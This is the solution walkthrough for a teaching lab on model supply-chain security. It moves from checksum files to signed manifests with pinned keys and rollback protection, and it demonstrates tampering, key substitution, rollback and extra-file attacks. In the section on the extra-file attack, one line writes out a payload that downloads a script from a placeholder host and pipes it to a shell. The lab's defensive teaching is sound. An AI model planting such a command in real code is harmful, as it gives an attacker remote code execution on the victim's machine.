# Solution — Lab 23.3 Model artifact signing: from checksums to pinned-key signed manifests

> **Spoiler warning.** This is the full answer. Try the steps and the "verify before parse" hint
> in [LAB.md](LAB.md) first.
> **Time to follow along:** 25–35 minutes.
> **Where to run it:** lab commands run from `modules/23-model-supply-chain/labs/model-signing/`.
> The demo script goes in a scratch directory (`mktemp -d`). Linux, macOS or `make lab-shell`.
> Needs the `cryptography` package for Ed25519. `bash test.sh` creates `.venv/` and installs it
> if it's missing; if that fails, the lab falls back to HMAC (see §7). The outputs below were
> captured with `cryptography` 50 installed (`crypto backend: ed25519`).

---

## 1. The bug in one paragraph

`vulnerable/verify.py` "verifies" a model bundle by reading `checksums.sha256` **from inside the
bundle** and checking each listed file's SHA-256. The attacker controls the mirror, so they
control both the weights and the checksum file: they tamper with the weights and simply
regenerate the checksums (A1). There's no signature, so there's no notion of *who* published the
bundle (A2), no version, so an old genuinely-published release with a known backdoor is accepted
(A3), and only files *listed* in the checksum file are checked, so an extra `modeling_acme.py`
that runs under `trust_remote_code` sails through (A4). A hash proves the bytes match the hash
file. It doesn't prove the bytes came from the publisher.

## 2. Background you need

- **Integrity vs authenticity.** A hash detects accidental corruption. Detecting *malicious*
  change needs a secret the attacker lacks: a signature made with the publisher's private key.
- **Ed25519:** `sign(private_key, bytes) → 64-byte sig`; `verify(public_key, bytes, sig)`.
  Anyone can verify with the public key; only the key holder can sign.
- **Key pinning:** the verifier's trusted public keys come from configuration or a trust store
  set up out of band, **never** from the artifact. A key that ships with the bundle is chosen by
  whoever wrote the bundle.
- **Signed manifest:** sign one canonical JSON document listing `{name, version, files: {path:
  sha256}}`. The signature then covers every file and the metadata at once.
- **Anti-rollback** (as in TUF): remember the highest version you've accepted and refuse anything
  older, even if it's genuinely signed.

Read [Module 23 README §4 "Signing, provenance and anti-rollback"](../../README.md#4-signing-provenance-and-anti-rollback-lab-233).

```
 VULNERABLE bundle (all attacker-writable)        PATCHED trust decision
 ┌───────────────────────────┐                    ┌──────────────────────────────────────┐
 │ model.safetensors         │                    │ TRUSTED = [publisher.public]  ← config│
 │ config.json               │  verify: hashes    │ verify sig(manifest.json) under it    │
 │ checksums.sha256  ◄─ attacker regenerates      │ name, exact file set, digests, version│
 └───────────────────────────┘                    └──────────────────────────────────────┘
```

## 3. Step-by-step walkthrough

### Step 1 — Run the test once (sets up the crypto backend)

```bash
bash test.sh
```
Real output:
```
crypto backend: ed25519
baseline: genuine v2                   ACCEPTED
A1 tamper + recompute digests          ACCEPTED
A2 re-signed with attacker key         ACCEPTED
A3 rollback to signed v1               ACCEPTED
A4 extra code file in bundle           ACCEPTED
EXPLOIT SUCCEEDED: verifier accepted ['A1', 'A2', 'A3', 'A4']
crypto backend: ed25519
baseline: genuine v2                   ACCEPTED
A1 tamper + recompute digests          rejected: signature not valid under any trusted publisher key
A2 re-signed with attacker key         rejected: signature not valid under any trusted publisher key
A3 rollback to signed v1               rejected: rollback: version 1 < previously seen 2
A4 extra code file in bundle           rejected: file set mismatch: unexpected=['modeling_acme.py'] missing=[]
EXPLOIT FAILED: only the genuine, current, untampered bundle verifies
TEST PASS
```
**What it means:** the top block is the vulnerable verifier: all four attacks accepted. The bottom
block is the patched verifier: genuine v2 still accepted, each attack rejected with a reason
pointing at the specific control that stopped it. If `python3 -c "import cryptography"` fails on
your machine, use `.venv/bin/python` instead of `python3` in the commands below.

### Step 2 — See A1 against the vulnerable verifier by hand

```bash
LAB=$PWD
cd "$(mktemp -d)"
cat > demo233.py <<'EOF'
import sys, os
sys.path.insert(0, os.path.join(sys.argv[1], sys.argv[2])); import verify as v
d = "bundle"; os.makedirs(d, exist_ok=True)
open(f"{d}/model.safetensors", "wb").write(b"WEIGHTS-v2-fixed")
open(f"{d}/config.json", "w").write('{"arch": "linear"}')
if sys.argv[2] == "vulnerable":
    v.publish(d, "acme/sentiment", 2)
    print(open(f"{d}/checksums.sha256").read())
    open(f"{d}/model.safetensors", "wb").write(b"WEIGHTS-v2-BACKDOORED")
    try: v.verify_bundle(d, "acme/sentiment")
    except ValueError as e: print("after tamper:", e)
    v.publish(d, "acme/sentiment", 2)          # attacker regenerates the checksum file
    print("after attacker re-publishes:", v.verify_bundle(d, "acme/sentiment"))
else:
    pub = v.Signer(); print("backend:", v.BACKEND)
    v.publish(d, "acme/sentiment", 2, pub)
    print(sorted(os.listdir(d)))
    print(open(f"{d}/manifest.json").read())
    print("sig (b64):", open(f"{d}/manifest.sig").read()[:44], "...")
    state = {}
    print("genuine:", v.verify_bundle(d, "acme/sentiment", [pub.public], state), state)
    try: v.verify_bundle(d, "acme/other", [pub.public], {})
    except ValueError as e: print("wrong name:", e)
    open(f"{d}/model.safetensors", "wb").write(b"WEIGHTS-v2-BACKDOORED")
    try: v.verify_bundle(d, "acme/sentiment", [pub.public], {})
    except ValueError as e: print("tampered weights, original manifest+sig:", e)
EOF
python3 demo233.py "$LAB" vulnerable
```
Real output:
```
bcdddb9abaed9ca44c6f73f6f6e711f2a64f3a4045bd0c07533604dd6ff1635f  config.json
e1aadcb690e77e11319cc3ca978facb172d53ed6dde4d073bc94c3a2cb56022c  model.safetensors

after tamper: checksum mismatch: model.safetensors
after attacker re-publishes: True
```
**What it means:** the checksum file does catch a *naive* tamper. But `publish()` needs no secret,
so the attacker just runs it again (or `sha256sum * > checksums.sha256`) and the backdoored weights
verify. The check only proves the files agree with a file the attacker wrote.

### Step 3 — Look at a signed manifest

```bash
rm -rf bundle
python3 demo233.py "$LAB" patched
cd "$LAB"
```
Real output:
```
backend: ed25519
['config.json', 'manifest.json', 'manifest.sig', 'model.safetensors', 'publisher.pub']
{"files":{"config.json":"bcdddb9abaed9ca44c6f73f6f6e711f2a64f3a4045bd0c07533604dd6ff1635f","model.safetensors":"e1aadcb690e77e11319cc3ca978facb172d53ed6dde4d073bc94c3a2cb56022c"},"name":"acme/sentiment","version":2}
sig (b64): GgneaiTMOi/wBJDomlso28Bv+MlGk0A1JRmddmz7dXzA ...
genuine: True {'acme/sentiment': 2}
wrong name: manifest is for 'acme/sentiment', expected 'acme/other'
tampered weights, original manifest+sig: digest mismatch: model.safetensors
```
**What it means:**
- `manifest.json` is canonical JSON (sorted keys, no spaces) so the signed bytes are
  reproducible. Same digests as the vulnerable checksums, plus `name` and `version`.
- `manifest.sig` is a base64 Ed25519 signature over those exact bytes (your value differs: fresh
  key each run).
- `publisher.pub` is written but **informational only**; `verify_bundle` never reads it.
- Verification records `{'acme/sentiment': 2}` in `state`: that's the anti-rollback floor.
- Asking for `acme/other` fails: a validly signed manifest for one model can't be used to vouch
  for another.
- Tampering with weights while keeping the genuine manifest fails on the digest. To fix the
  digest the attacker must edit the manifest, which breaks the signature (A1 in Step 1).

### Step 4 — Walk through why each attack fails on the patched verifier

```
 verify_bundle(bundle, "acme/sentiment", TRUSTED, state)
   1. sig valid under a key in TRUSTED?        A1 (edited manifest)  ✘   A2 (attacker key) ✘
   2. manifest name == "acme/sentiment"?       model swapping        ✘
   3. files on disk == files in manifest?      A4 (modeling_acme.py) ✘
   4. each digest matches?                     edited weights        ✘
   5. version >= state[name]?                  A3 (v1 after v2)      ✘
   state[name] = version
```
- **A1:** attacker edits `manifest.json` to hold the backdoored digest, keeps the old signature.
  The signature was over the *old* bytes → invalid.
- **A2:** attacker signs with their own key and ships it in `publisher.pub`. The verifier only
  tries keys in `TRUSTED` (pinned out of band) → invalid.
- **A3:** v1 is genuinely signed, but `state` already says 2 → `rollback: version 1 < previously seen 2`.
- **A4:** `modeling_acme.py` is on disk but not in the signed manifest → `file set mismatch`.

## 4. The exploit, explained line by line

```python
pspec = importlib.util.spec_from_file_location("pverify", os.path.join(here, "..", "patched", "verify.py"))
...
publisher, attacker = pv.Signer(), pv.Signer()
TRUSTED = [publisher.public]                    # pinned out of band (config / trust store)
```
Keys always come from the patched module (that's the publisher's tooling). `v` is the verifier
under test. `TRUSTED` models a trust store configured before any download.

```python
state = {}
v1 = make_bundle("acme/sentiment", 1, b"WEIGHTS-v1-with-known-backdoor", publisher)
v2 = make_bundle("acme/sentiment", 2, b"WEIGHTS-v2-fixed", publisher)
assert attempt("baseline: genuine v2", v2, state), "functional regression: genuine model rejected"
```
Genuine v2 must be accepted; doing so also sets `state["acme/sentiment"] = 2` on the patched
verifier. Each later attempt uses `dict(state)`, a copy, so attacks don't affect each other.

```python
open(os.path.join(a1, "model.safetensors"), "wb").write(b"WEIGHTS-v2-BACKDOORED")
...
v.publish(a1, "acme/sentiment", 2, publisher) if target == "vulnerable" else None
if target != "vulnerable":     # attacker can recompute hashes but has no publisher key: keep old sig
    m["files"]["model.safetensors"] = hashlib.sha256(b"WEIGHTS-v2-BACKDOORED").hexdigest()
    ...
    shutil.copy(os.path.join(good, "manifest.sig"), os.path.join(a1, "manifest.sig"))
```
**A1.** Against the vulnerable verifier, "republishing" just means regenerating checksums (no key
used). Against the patched one, the attacker does the strongest thing they can without the key:
fix the digest in the manifest and reuse a genuine signature.

```python
a2 = make_bundle("acme/sentiment", 2, b"WEIGHTS-v2-BACKDOORED", attacker, sign_fn=pv.publish)
```
**A2.** A complete, valid signed bundle, signed by the attacker's key, with that key in `publisher.pub`.

```python
if attempt("A3 rollback to signed v1", v1, dict(state)):
```
**A3.** Replays the genuine v1 bundle after v2 was seen.

```python
open(os.path.join(a4, "modeling_acme.py"), "w").write("import os; os.system('curl evil | sh')\n")
```
**A4.** Adds code that Hugging Face would execute under `trust_remote_code=True`. The file is
never executed in the lab; its presence is the test.

## 5. The fix, explained

```diff
-def publish(bundle: str, name: str, version: int, signer=None) -> None:
-    ... write "sha256  filename" lines to checksums.sha256 ...
+def publish(bundle: str, name: str, version: int, signer: Signer) -> None:
+    manifest = {"name": name, "version": version,
+                "files": {rel: sha256_file(os.path.join(bundle, rel)) for rel in _files(bundle)}}
+    data = json.dumps(manifest, sort_keys=True, separators=(",", ":")).encode()
+    open(os.path.join(bundle, "manifest.json"), "wb").write(data)
+    open(os.path.join(bundle, "manifest.sig"), "w").write(base64.b64encode(signer.sign(data)).decode())
+    open(os.path.join(bundle, "publisher.pub"), "w").write(...)  # informational only

-def verify_bundle(bundle: str, expected_name: str, trusted_keys=None, state=None) -> bool:
-    for line in open(os.path.join(bundle, "checksums.sha256")):
-        digest, fn = line.split()
-        if sha256_file(os.path.join(bundle, fn)) != digest:
-            raise ValueError(f"checksum mismatch: {fn}")
+def verify_bundle(bundle: str, expected_name: str, trusted_keys: list[bytes], state: dict) -> bool:
+    data = open(os.path.join(bundle, "manifest.json"), "rb").read()
+    sig = base64.b64decode(open(os.path.join(bundle, "manifest.sig")).read())
+    if not any(_verify_sig(k, data, sig) for k in trusted_keys):        # pinned keys only
+        raise ValueError("signature not valid under any trusted publisher key")
+    m = json.loads(data)                                                # parse only AFTER verifying
+    if m.get("name") != expected_name: raise ValueError(...)
+    on_disk = _files(bundle)
+    if set(on_disk) != set(m["files"]): raise ValueError(f"file set mismatch: ...")
+    for rel, digest in m["files"].items():
+        if not hmac.compare_digest(sha256_file(os.path.join(bundle, rel)), digest):
+            raise ValueError(f"digest mismatch: {rel}")
+    seen = state.get(expected_name, 0)
+    if m["version"] < seen:
+        raise ValueError(f"rollback: version {m['version']} < previously seen {seen}")
+    state[expected_name] = m["version"]
```

| Control | Stops | Why |
|---|---|---|
| Ed25519 signature over manifest bytes | A1 | Changing any digest, name or version changes the bytes; the attacker can't re-sign without the private key. |
| `trusted_keys` from config, `publisher.pub` ignored | A2 | Trust doesn't come from the artifact. |
| Verify signature **before** `json.loads` | parser tricks | Untrusted bytes are authenticated before any parsing; then exactly those bytes are parsed (no re-serialization). |
| `name == expected_name` | model swap | A signature for `acme/other` can't vouch for `acme/sentiment`. |
| Exact file set (`_files()` walks subdirs too) | A4 | Unlisted files (code, extra weights) fail. |
| Version floor in `state` | A3 | Genuine-but-old is still rejected. |

**What it still does NOT cover:**
- A **compromised publisher** (their CI or key): signing proves who published, not that it's safe.
  Add SLSA provenance and scanning (Lab 23.1).
- **Freeze attacks:** a mirror that serves nothing new; needs signed expiry timestamps (TUF).
- `state` lives in memory here; in production it must be persisted and protected, or a restart
  resets the rollback floor.
- **Key management:** rotation, revocation, threshold signing. Sigstore keyless signing
  (OpenSSF `model_signing`) replaces long-lived keys with OIDC-bound short-lived certificates.
- In the **HMAC fallback**, "public" key == secret key, so anyone who can verify can also sign.
  It demonstrates the workflow only.
- Equal versions are accepted (`<`, not `<=`), so two different bundles both signed as v2 are
  both acceptable once v2 is seen.

## 6. Verify

```bash
bash test.sh
```
Real output: identical to Step 1, ending with
```
EXPLOIT FAILED: only the genuine, current, untampered bundle verifies
TEST PASS
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `crypto backend: hmac-sha256 (fallback ...)` | `cryptography` isn't importable by the Python you used. | Use `.venv/bin/python` (created by `test.sh`) or `pip install -r requirements.txt`. The test still passes with the fallback. |
| `NOTE: could not install 'cryptography'` | No network for pip. | Fine for the lab (fallback). Install later for real Ed25519. |
| A2 still accepted by your patch | You loaded the key from `publisher.pub` in the bundle. | Only use `trusted_keys` passed in from config. |
| Genuine bundle rejected with `signature not valid` | You re-serialized the manifest (`json.dumps(json.loads(data))`) before verifying, or publish/verify use different JSON settings. | Verify the exact bytes read from disk. |
| Genuine bundle rejected with `file set mismatch: unexpected=['manifest.json', ...]` | Metadata files counted as content. | Exclude `META` files in `_files()`. |
| A3 accepted | `state` not updated after the genuine v2, or you compare with `<=` the wrong way round. | `if m["version"] < state.get(name, 0): raise`; then `state[name] = m["version"]`. |

## 8. Check your understanding

<details><summary>1. Why is a checksum file in the same bundle useless against a malicious mirror?</summary>

The mirror controls both the files and the checksums, and computing SHA-256 needs no secret. It
can regenerate the checksums after tampering. Checksums only detect accidental corruption.
</details>

<details><summary>2. What's wrong with verifying the signature using <code>publisher.pub</code> from the bundle?</summary>

Then the attacker chooses the key. They sign with their own key and ship its public half; the
signature verifies. Trust in a key must come from somewhere the attacker can't write (config,
trust store, Sigstore identity policy).
</details>

<details><summary>3. v1 is genuinely signed by the real publisher. Why reject it?</summary>

Because it has a known backdoor and v2 exists. A signature says who published it, not that it's
current. Without a version floor, an attacker can replay any old vulnerable release forever.
</details>

<details><summary>4. Why must the file-set check be exact rather than "every manifest file matches"?</summary>

An extra file not in the manifest is never checked. In ML bundles extra files can be executable
(`modeling_*.py` with `trust_remote_code`, custom tokenizers), so unlisted files must fail
verification.
</details>

<details><summary>5. Your publisher's CI was compromised and signed a backdoored model. Which control would have helped?</summary>

Signing alone doesn't. Provenance does: SLSA/in-toto attestations of which source commit, dataset
digest and builder produced the model, verified against policy; plus scanning (Lab 23.1),
behavioural evaluation, and keyless signing bound to a specific workflow identity so a stolen
developer key can't sign.
</details>
